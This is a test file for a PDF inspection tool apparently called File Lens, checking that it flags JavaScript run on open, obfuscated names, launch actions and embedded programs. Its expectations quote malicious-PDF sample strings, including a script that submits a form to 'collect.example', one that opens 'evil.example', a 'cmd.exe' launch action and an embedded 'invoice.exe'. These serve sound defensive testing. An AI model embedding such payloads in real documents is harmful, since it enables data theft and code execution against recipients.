// ============================================================
// ORIGINAL SOFTWARE
//
// Creator: Randy Vickers
// Software Architect: Randy Vickers
// Copyright (c) 2026 Randy Vickers
//
// License: MIT
// File Lens is distributed under the MIT License, permitting use,
// modification, redistribution, and commercial application, subject to
// preservation of the original copyright and license notices; attribution
// to File Lens by Randy Vickers is encouraged.
// See the LICENSE file.
// ============================================================
import { describe, it, expect } from 'vitest';
import { existsSync, readFileSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import { join } from 'node:path';
import { inspectPdf } from './pdf';
import { sample } from './testSamples';

const T = join(__dirname, 'testdata');
const load = (f: string) => inspectPdf(new Uint8Array(readFileSync(f)));
const RECEIPT = sample('receipt.pdf');

describe('PDF inspection (test files checked with poppler: pdfinfo -js, pdfdetach -list)', () => {
  it('finds JavaScript that runs on open, the form submission inside it, and links', async () => {
    const r = await load(join(T, 'js-open.pdf'));
    expect(r.javascript.map((j) => j.code)).toEqual(["app.alert('opened'); this.submitForm('https://collect.example/x');"]);
    expect(r.findings.find((f) => f.id === 'pdf-js')?.severity).toBe('high');
    expect(r.uris).toEqual(['https://example.org/help']);
    expect(r.pages).toBe(1);
  });
  it('finds JavaScript in a compressed stream behind an escaped name', async () => {
    const r = await load(join(T, 'js-hidden.pdf'));
    expect(r.javascript.map((j) => j.code)).toEqual(['var h = "hidden"; app.launchURL("https://evil.example/");']);
    expect(r.findings.map((f) => f.id)).toContain('pdf-obfuscated-names');
  });
  it('finds JavaScript inside an object stream', async () => {
    const r = await load(join(T, 'js-objstm.pdf'));
    expect(r.objectStreams).toBe(1);
    expect(r.version).toBe('1.5');
    expect(r.javascript.map((j) => j.code)).toEqual(["app.alert('from object stream');"]);
  });
  it('finds launch actions and embedded programs', async () => {
    const r = await load(join(T, 'launch-embed.pdf'));
    expect(r.launch[0]).toContain('cmd.exe');
    expect(r.openAction[0]).toContain('/S /Launch');
    expect(r.embeddedFiles).toEqual(['invoice.exe']);
    expect(r.findings.find((f) => f.id === 'pdf-embedded')?.severity).toBe('high');
    expect(r.findings.find((f) => f.id === 'pdf-launch')?.severity).toBe('high');
  });
  it.skipIf(!existsSync(RECEIPT))('a real receipt: same pages and version as pdfinfo, no scripts or attachments', async () => {
    const info = execFileSync('pdfinfo', [RECEIPT], { encoding: 'utf8' });
    const r = await load(RECEIPT);
    expect(r.pages).toBe(Number(/Pages:\s+(\d+)/.exec(info)![1]));
    expect(r.version).toBe(/PDF version:\s+([\d.]+)/.exec(info)![1]);
    expect(r.javascript).toEqual([]);
    expect(r.embeddedFiles).toEqual([]);
    expect(r.findings.filter((f) => f.severity === 'high' || f.severity === 'medium')).toEqual([]);
  });
});
